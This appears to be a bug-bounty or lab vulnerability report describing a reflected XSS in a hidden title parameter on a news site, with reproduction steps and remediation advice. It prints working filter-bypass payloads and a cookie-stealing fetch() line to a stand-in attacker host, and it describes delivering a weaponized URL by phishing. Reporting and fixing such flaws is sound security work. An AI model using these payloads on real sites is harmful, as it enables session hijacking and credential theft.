## Title
Unauthenticated Reflected XSS in Hidden title Parameter via `</title>` Context Breakout Allows Arbitrary JavaScript Execution

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
An unauthenticated Reflected Cross-Site Scripting (`XSS`) vulnerability exists in the news page at `https://news.pwnedbox.site/`. The visible input fields are encoded, but a hidden `title` parameter reflects user input into a `<title>` context. The `<script>` tag and its case variants are filtered, but the filter can be bypassed by closing the `<title>` element with `</title>` and injecting an `<ImG srC=x onerror=...>` handler, which executes arbitrary JavaScript in a victim's browser.

## Vulnerable Endpoint
`https://news.pwnedbox.site/`

## Payload Used
```
  cybrnoob'"</title><ImG srC=x onerror=alert(1)>
  cybrnoob'"</title><ImG srC=x onerror=&#97;lert(1)>
  cybrnoob'"</title><ImG srC=x onerror=fetch('https://attacker.tld/steal?c='+document.cookie)>
```
## POC / Steps to Reproduce
1. Interacting with the text boxes at `https://news.pwnedbox.site/` leads us to disovering both input is encoded as can be seen from the source code.
    <img width="960" height="540" alt="SCR-20261129-dihu" src="https://github.com/user-attachments/assets/3c4be34d-5bd5-4a88-b950-98d5b4baba05" />
    <img width="960" height="540" alt="SCR-20261129-diik" src="https://github.com/user-attachments/assets/80c4c840-8e13-4c53-9490-619e76ce0ef2" />
    
2. Searching for other hidden parameters, we find the `title` parameter.
    <img width="660" height="144" alt="Screenshot 2026-11-29 at 11 26 46 AM" src="https://github.com/user-attachments/assets/a44830d6-0884-47e3-b7a6-240a577a427e" />

3. Insert the payload into the parameter to see if it is reflected.
  - Here it is found that the `<script>` tag with its uppercase and lowercase combinations is being filtered.
  - Also, the `<title>` tag needs to be escaped.
  <img width="960" height="540" alt="SCR-20261129-kofg" src="https://github.com/user-attachments/assets/34d52cf8-5c22-4e95-b08f-015d700cb040" />

4. Trying other payloads like `cybrnoob'"</title><ImG srC=x onerror=alert(1)>` shows payload execution and is reflected in the source code.
    <img width="960" height="540" alt="SCR-20261129-komx" src="https://github.com/user-attachments/assets/c72faf5d-e6c8-4d0a-8f91-f2f869f390e5" />
    <img width="960" height="540" alt="SCR-20261129-koos" src="https://github.com/user-attachments/assets/19a813d4-dcc5-485c-957e-068b34182b31" />

5. Craft a weaponized URL (e.g., `https://news.pwnedbox.site/?title=</title><ImG srC=x onerror=fetch('https://attacker.tld/steal?c='+document.cookie)>`) and deliver it to a victim via phishing, malicious link, or social engineering; upon opening the link, the payload executes in the victim's browser origin without any user interaction beyond clicking the link.

## Impact / Risk
1. An attacker can steal session cookies and impersonate the victim.
2. Malicious script can display fake login forms and steal credentials.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat the title parameter as untrusted even though it is hidden from the UI.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. Values placed inside a <title> element must be HTML-entity encoded so that `</title>` cannot break out of the context.
5. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
